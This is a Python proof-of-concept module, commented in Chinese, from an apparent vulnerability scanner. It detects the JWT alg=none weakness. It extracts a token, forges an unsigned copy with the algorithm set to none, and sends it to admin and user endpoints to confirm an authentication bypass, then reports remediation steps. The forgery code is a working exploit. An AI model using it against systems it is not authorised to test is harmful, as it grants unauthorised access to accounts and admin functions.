"""JWT None Algorithm 攻击检测 POC

检测目标是否存在 JWT alg=none 漏洞。
攻击原理：将 JWT 头部的算法改为 "none"，清空签名部分，
诱导服务端跳过签名验证。
"""

import json
import base64
import re
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH, SEVERITY_INFO


class JWTNoneAlgorithmPOC(BasePOC):
    tags = ["jwt", "auth"]
    name = "JWT None Algorithm 攻击"
    severity = SEVERITY_HIGH
    category = "认证漏洞"

    # 用于跟踪响应状态变化的敏感端点
    SENSITIVE_PATHS = [
        "/api/user", "/api/profile", "/api/me", "/api/account",
        "/user/info", "/profile", "/account", "/admin",
        "/api/admin", "/api/users", "/api/v1/user",
    ]

    async def check(self) -> Optional[bool]:
        # 1. 从请求中提取 JWT
        token, source = await self._extract_jwt()
        if not token:
            return None

        # 2. 尝试 alg=none 绕过
        self.logger.log(f"  [JWT] 发现 JWT ({source})，尝试 alg=none 绕过...")
        forged = self._forge_none_alg(token)
        if not forged:
            return None

        # 3. 找一个需要认证的端点测试
        for path in self.SENSITIVE_PATHS:
            test_url = f"{self.target.url.rstrip('/')}{path}"
            # 基线：不带 token
            base_resp = await self.http.get(test_url, headers={"Authorization": ""})
            if not base_resp:
                continue
            base_status = base_resp["status"]

            # 攻击：带伪造 token
            resp = await self.http.get(
                test_url,
                headers={"Authorization": f"Bearer {forged}"},
            )
            if not resp:
                continue

            # 如果伪造 token 返回 2xx 且基线返回 401/403，则确认漏洞
            if (
                resp["status"] in (200, 201, 202, 204)
                and base_status in (401, 403, 302)
            ):
                baseline_text = base_resp.get("text", "")
                test_text = resp.get("text", "")
                # 防止将公开端点误报为漏洞
                if baseline_text != test_text:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=test_url,
                        detail=(
                            f"JWT alg=none 攻击成功：伪造 token 可访问 {test_url}\n"
                            f"来源: {source}"
                        ),
                        evidence=(
                            f"原始 JWT（头部）: {self._decode_part(token.split('.')[0])}\n"
                            f"伪造 JWT（alg=none）: {forged}\n"
                            f"基线状态码: {base_status}（未授权），"
                            f"攻击状态码: {resp['status']}（绕过成功）"
                        ),
                        solution=(
                            "1. JWT 库明确禁用 alg=none 支持\n"
                            "2. 服务端必须显式校验算法白名单（只允许 RS256/HS256 等）\n"
                            "3. 更新 JWT 库到最新版本"
                        ),
                        request_raw=resp.get("request_raw", ""),
                        response_raw=resp.get("response_raw", ""),
                    ))
                    return True

        # 未直接绕过，尝试获取更多信息
        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}(信息)",
            severity=SEVERITY_INFO,
            target=self.target.url,
            detail=f"目标使用 JWT，已提取 token 但未成功绕过 alg=none（来源: {source}）",
            evidence=(
                f"JWT Header: {self._decode_part(token.split('.')[0])}\n"
                f"JWT Payload: {self._decode_part(token.split('.')[1]) if '.' in token else 'N/A'}"
            ),
            solution="验证 JWT 库是否已修复 alg=none 漏洞，建议做额外手工测试",
        ))
        return None

    async def _extract_jwt(self) -> tuple:
        """从当前会话中提取 JWT token"""
        # 方法1: 从 http.cookies 中查找
        for name, value in self.http.cookies.items():
            if self._is_jwt(value):
                return value, f"Cookie({name})"

        # 方法2: 发送请求，从 Set-Cookie 中查找
        resp = await self.http.get(self.target.url)
        if resp:
            set_cookie = resp.get("headers", {}).get("Set-Cookie", "")
            for part in set_cookie.split(","):
                for segment in part.split(";"):
                    segment = segment.strip()
                    if "=" in segment:
                        name, val = segment.split("=", 1)
                        if self._is_jwt(val):
                            return val, f"Set-Cookie({name})"

            # 方法3: 从响应体中搜索 JWT pattern
            text = resp.get("text", "")
            jwt_pattern = re.compile(r'[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+')
            for match in jwt_pattern.finditer(text):
                candidate = match.group()
                if self._is_jwt(candidate):
                    return candidate, "ResponseBody"

        return None, None

    def _is_jwt(self, value: str) -> bool:
        """判断字符串是否为 JWT"""
        if not value or "." not in value:
            return False
        parts = value.split(".")
        if len(parts) != 3:
            return False
        try:
            # 验证头部是否为合法 base64-encoded JSON
            header = self._decode_part(parts[0])
            if not header:
                return False
            h = json.loads(header)
            return "alg" in h
        except Exception:
            return False

    def _forge_none_alg(self, token: str) -> Optional[str]:
        """构造 alg=none 的伪造 JWT"""
        parts = token.split(".")
        if len(parts) != 3:
            return None
        try:
            header = json.loads(self._decode_part(parts[0]))
            header["alg"] = "none"
            # 移除可能干扰的其他字段
            header.pop("jwk", None)
            header.pop("jku", None)
            header.pop("kid", None)
            new_header = self._encode_part(json.dumps(header, separators=(",", ":")))
            # 保留原始 payload，移除签名
            return f"{new_header}.{parts[1]}."
        except Exception:
            return None

    @staticmethod
    def _decode_part(part: str) -> str:
        """Base64 decode JWT segment"""
        try:
            # JWT 使用 URL-safe base64，补齐填充
            padded = part + "=" * (4 - len(part) % 4)
            return base64.urlsafe_b64decode(padded).decode("utf-8")
        except Exception:
            return ""

    @staticmethod
    def _encode_part(data: str) -> str:
        """Base64 encode JWT segment (URL-safe, stripped padding)"""
        return base64.urlsafe_b64encode(data.encode()).rstrip(b"=").decode()
